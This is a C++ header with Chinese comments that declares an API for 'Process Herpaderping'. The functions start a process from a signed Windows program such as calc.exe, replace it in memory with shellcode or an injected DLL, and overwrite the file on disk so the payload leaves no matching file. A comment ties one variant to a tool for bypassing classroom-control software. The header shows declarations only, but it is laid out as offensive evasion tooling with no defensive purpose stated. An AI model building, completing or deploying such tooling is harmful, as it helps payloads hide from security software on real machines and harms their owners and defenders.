// herpaderp.h - Process Herpaderping (合法 PE 做跳板, 内存替换, 让磁盘无对应文件)
// 两条实现链:
//   主方案 HerpaderpRaw/HerpaderpAndInjectDll —— CreateProcessInternalW + 合法 PE 句柄 + 内存替换
//     依赖合法签名 PE 跳板（calc.exe/notepad.exe）
//   备用 HerpaderpNative —— NtCreateSection(SEC_IMAGE) + NtCreateProcessEx + 磁盘 pattern 擦写
//     参考 Johnny Shaw (github.com/jxy-s/herpaderping) 原版，原生内核链，不依赖合法 PE 跳板
#pragma once
#include <windows.h>
#include <string>

namespace herpaderp {

struct Result {
    bool success = false;
    DWORD pid = 0;
    std::wstring error;
};

// ── 主方案（轻量，依赖合法 PE 跳板）────────────────────────────────

// 变体 A: 写入原始 Shellcode (PIC), Rax/Eax 直接指向 payload
Result HerpaderpRaw(const wchar_t* legitimateExe,
                    const void* payload, size_t payloadSize,
                    bool resumeNow = true);

// 变体 B: Herpaderp + DLL 注入（更适合 JiYuTrainer）
Result HerpaderpAndInjectDll(const wchar_t* legitimateExe,
                             const wchar_t* dllPath);

// ── 备用方案（原生内核链，参考 Johnny Shaw 原版重写）───────────────

// 完整 Herpaderping：
//   SourceBin(Payload) → CopyTo TargetFile → NtCreateSection(SEC_IMAGE) 
//   → NtCreateProcessEx(sectionHandle) → NtCreateThreadEx 触发回调
//   → 擦写磁盘 TargetFile(用 pattern 随机字节/0x00)
// 不依赖合法签名 PE，Payload 自己就是要执行的二进制
Result HerpaderpNative(const wchar_t* sourceBin,
                       const wchar_t* targetFile,
                       bool obfuscateDisk = true,
                       bool resumeNow = true);

// ── 独立磁盘擦写工具 ──

// 把 filePath 开头 4KB 用 pattern 覆盖（0x00 或随机字节）
// 主方案成功后也可以单独调这个增强磁盘掩盖
bool OverwriteFileWithPattern(const wchar_t* filePath,
                              bool useRandomBytes = false,
                              DWORD patternLen = 4096);

// ── 便捷封装 ──

// 自动挑一个合法 PE（依次尝试 calc.exe / notepad.exe / mspaint.exe）
Result HerpaderpAuto(const void* payload, size_t payloadSize, bool resumeNow = true);
Result HerpaderpAutoInjectDll(const wchar_t* dllPath);
std::wstring FindLegitimatePe(const wchar_t* preferName = nullptr);

} // namespace herpaderp
